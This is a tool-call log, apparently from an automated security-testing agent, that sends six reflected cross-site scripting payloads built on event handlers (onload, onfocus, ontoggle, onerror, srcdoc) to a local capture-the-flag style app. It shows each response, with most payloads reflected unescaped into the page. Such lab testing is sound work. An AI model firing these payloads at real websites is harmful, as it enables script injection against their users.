# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: xss_alt_tags_test
- **Call ID**: 3EfKy8PqiOTZQ2mXBxfk4kiBx0U

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32865
concurrent: 6
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%3E%3Cbody%20onload%3Dalert('X'%2B'SS')%3E
    /page?name=%22%3E%3Cinput%20onfocus%3Dalert('X'%2B'SS')%20autofocus%3E
    /page?name=%22%3E%3Cdetails%20open%20ontoggle%3Dalert('X'%2B'SS')%3E
    /page?name=%22%3E%3Cmarquee%20onstart%3Dalert('X'%2B'SS')%3E
    /page?name=%22%3E%3Cvideo%20src%3Dx%20onerror%3Dalert('X'%2B'SS')%3E
    /page?name=%22%3E%3Ciframe%20srcdoc%3D%22%3Cscript%3Ealert('X'%2B'SS')%3C%2Fscript%3E%22%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/6] /page?name=%22%3E%3Cvideo%20src%3Dx%20onerror%3Dalert('X'%2B'SS')%3E -> Status: 200, Size: 939 bytes
[info] [6/6] /page?name=%22%3E%3Ciframe%20srcdoc%3D%22%3Cscript%3Ealert('X'%2B'SS')%3C%2Fscript%3E%22%3E -> Status: 200, Size: 920 bytes
[info] [1/6] /page?name=%22%3E%3Cbody%20onload%3Dalert('X'%2B'SS')%3E -> Status: 200, Size: 931 bytes
[info] [3/6] /page?name=%22%3E%3Cdetails%20open%20ontoggle%3Dalert('X'%2B'SS')%3E -> Status: 200, Size: 941 bytes
[info] [2/6] /page?name=%22%3E%3Cinput%20onfocus%3Dalert('X'%2B'SS')%20autofocus%3E -> Status: 200, Size: 943 bytes
[info] [4/6] /page?name=%22%3E%3Cmarquee%20onstart%3Dalert('X'%2B'SS')%3E -> Status: 500, Size: 290 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1908910231.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=%22%3E%3Cvideo%20src%3Dx%20onerror%3Dalert('X'%2B'SS')%3E
Status: 200
Size: 939 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:13:56 GMT
Content-Length: 939


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><video src=x onerror=alert('X'+'SS')>">
                </form>
            </div>
        </div>
    </html>


--- Request #6 ---
Path: /page?name=%22%3E%3Ciframe%20srcdoc%3D%22%3Cscript%3Ealert('X'%2B'SS')%3C%2Fscript%3E%22%3E
Status: 200
Size: 920 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:13:56 GMT
Content-Length: 920


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><iframe srcdoc="">">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%22%3E%3Cbody%20onload%3Dalert('X'%2B'SS')%3E
Status: 200
Size: 931 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:13:56 GMT
Content-Length: 931


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><body onload=alert('X'+'SS')>">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%22%3E%3Cdetails%20open%20ontoggle%3Dalert('X'%2B'SS')%3E
Status: 200
Size: 941 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:13:56 GMT
Content-Length: 941


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><details open ontoggle=alert('X'+'SS')>">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%22%3E%3Cinput%20onfocus%3Dalert('X'%2B'SS')%20autofocus%3E
Status: 200
Size: 943 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:13:56 GMT
Content-Length: 943


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><input onfocus=alert('X'+'SS') autofocus>">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%22%3E%3Cmarquee%20onstart%3Dalert('X'%2B'SS')%3E
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:13:56 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=%22%3E%3Cvideo%20src%3Dx%20onerror...   200      939       
[info] 6      /page?name=%22%3E%3Ciframe%20srcdoc%3D%22%3Cs...   200      920       
[info] 1      /page?name=%22%3E%3Cbody%20onload%3Dalert('X'...   200      931       
[info] 3      /page?name=%22%3E%3Cdetails%20open%20ontoggle...   200      941       
[info] 2      /page?name=%22%3E%3Cinput%20onfocus%3Dalert('...   200      943       
[info] 4      /page?name=%22%3E%3Cmarquee%20onstart%3Dalert...   500      290       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
